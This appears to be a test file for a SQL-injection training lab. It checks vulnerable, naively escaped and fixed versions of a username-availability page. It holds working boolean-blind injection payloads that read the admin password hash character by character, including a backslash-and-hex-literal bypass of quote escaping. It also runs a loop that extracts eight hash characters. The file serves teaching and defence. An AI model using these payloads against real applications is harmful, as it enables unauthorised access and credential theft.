import { test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, demoFences, getQuery, inAttacker, readTrace } from "./helpers.ts";

const base = (mode: string) => `${ORIGINS.shop}/v/sqli-boolean-blind/${mode}`;
const check = (mode: string, customer: string) => getQuery(`${base(mode)}/register`, { customer });

/** The page's one answer: true when it says the username is taken, false when available. */
const taken = async (mode: string, customer: string): Promise<boolean> => {
  const r = await check(mode, customer);
  assert.equal(r.status, 200);
  const yes = /That username is already taken\./.test(r.text);
  const no = /That username is available\./.test(r.text);
  assert.ok(yes !== no, `exactly one answer for ${customer}: ${r.text}`);
  return yes;
};

const TRUE = "erik.lund' AND '1'='1";
const FALSE = "erik.lund' AND '1'='2";
const F = "admin' AND substring(password_hash,1,1)='f' -- -";
const ZERO = "admin' AND substring(password_hash,1,1)='0' -- -";
// Naive: the backslash frees the quote, and hex literals (0x61646d696e is 'admin', 0x66 'f', 0x30 '0') need none.
const N_TRUE = "x\\' OR substring((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1)=0x66 -- -";
const N_FALSE = "x\\' OR substring((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1)=0x30 -- -";
// The older payload, numbers through ascii(): still a bypass, kept as a check of the same flaw.
const N_ASCII = "x\\' OR ascii(substring((SELECT password_hash FROM users WHERE id=1),1,1))=102 -- -";

test("vulnerable: true and false conditions give taken and available", async () => {
  assert.equal(await taken("vulnerable", "erik.lund"), true);
  assert.equal(await taken("vulnerable", "nobody.here"), false);
  assert.equal(await taken("vulnerable", TRUE), true);
  assert.equal(await taken("vulnerable", FALSE), false);
  const form = await (await fetch(`${base("vulnerable")}/register`)).text();
  const input = /<input [^>]*>/.exec(form)?.[0] ?? "";
  assert.match(input, /name="customer"/);
  for (const attr of ['autocomplete="off"', "data-1p-ignore", "data-bwignore", 'data-lpignore="true"', 'data-form-type="other"', 'spellcheck="false"']) {
    assert.ok(input.includes(attr), `${input} has ${attr}`);
  }
  assert.match(form, />Check</);
  assert.match(form, /<a href="\/v\/sqli-boolean-blind\/vulnerable\/register">Sign up<\/a>/);
  const done = await (await fetch(`${base("vulnerable")}/register?customer=nobody.here`)).text();
  assert.match(done, /<a [^>]*href="login"[^>]*>Create account<\/a>/);
  assert.match(done, /Accounts are created in store this season/);
});

test("vulnerable: the oracle reads the first hash character", async () => {
  assert.equal(await taken("vulnerable", F), true);
  assert.equal(await taken("vulnerable", ZERO), false);
  const r = await check("vulnerable", "x' OR 1=1 -- -");
  assert.match(r.text, /already taken/);
  const broken = await check("vulnerable", "x'");
  assert.match(broken.text, /That username is available\./, "an error counts as available");
  assert.doesNotMatch(broken.text, /syntax|ER_/i);
  await check("vulnerable", "trace-marker-6' AND '1'='1");
  const event = await readTrace("sqli-boolean-blind", (e) => e["kind"] === "sql" && String(e["detail"]).includes("trace-marker-6"));
  assert.ok(String(event["detail"]).startsWith("SELECT 1 FROM users WHERE username = 'trace-marker-6"), JSON.stringify(event));
});

test("naive: escaped quotes kill the plain oracle (both answers available)", async () => {
  assert.equal(await taken("naive", "erik.lund"), true);
  assert.equal(await taken("naive", "nobody.here"), false);
  for (const p of [TRUE, FALSE, F, ZERO]) assert.equal(await taken("naive", p), false, p);
});

test("naive: a backslash and hex literals revive it, and the trace shows the SQL the lesson prints", async () => {
  assert.equal(await taken("naive", N_TRUE), true);
  assert.equal(await taken("naive", N_FALSE), false);
  assert.equal(await taken("naive", N_ASCII), true);
  assert.deepEqual(await demoFences("A03/sql-injection/boolean-blind.md", "victim"), [TRUE, FALSE, F, ZERO, TRUE, N_TRUE, N_TRUE]);
  const marker = `x\\' OR substring((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1)=0x66 -- trace-marker-${Date.now()}`;
  await check("naive", marker);
  const event = await readTrace("sqli-boolean-blind", (e) => e["mode"] === "naive" && e["kind"] === "sql" && String(e["detail"]).includes(marker.slice(-24)));
  assert.equal(String(event["detail"]), `SELECT 1 FROM users WHERE username = 'x\\\\' OR substring((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1)=0x66 -- ${marker.slice(marker.indexOf("trace-marker"))}'`);
});

test("fixed: every payload is just a free username", async () => {
  assert.equal(await taken("fixed", "erik.lund"), true);
  assert.equal(await taken("fixed", "nobody.here"), false);
  for (const p of [TRUE, FALSE, F, ZERO, N_TRUE, N_FALSE, N_ASCII]) assert.equal(await taken("fixed", p), false, p);
});

test("the lesson's loop prints the first eight characters of the admin hash, one query per question", async () => {
  const fences = await demoFences("A03/sql-injection/boolean-blind.md");
  assert.equal(fences.length, 1);
  assert.ok(!fences[0]!.includes("\n"), "one line");
  assert.match(fences[0]!, /printf %s "\$c"/, "each character is printed as soon as it is found");
  const r = await inAttacker(fences, 60_000);
  assert.equal(r.code, 0, r.stderr);
  assert.match(r.stdout, /^fa19d0b2$/m);
  // What the trace strip shows while it runs: the loop's questions about the eighth character.
  const event = await readTrace("sqli-boolean-blind", (e) => e["mode"] === "vulnerable" && e["kind"] === "sql" && String(e["detail"]).includes("substring(password_hash,8,1)='2'"));
  assert.equal(String(event["detail"]), "SELECT 1 FROM users WHERE username = 'admin' AND substring(password_hash,8,1)='2' -- -'");
});
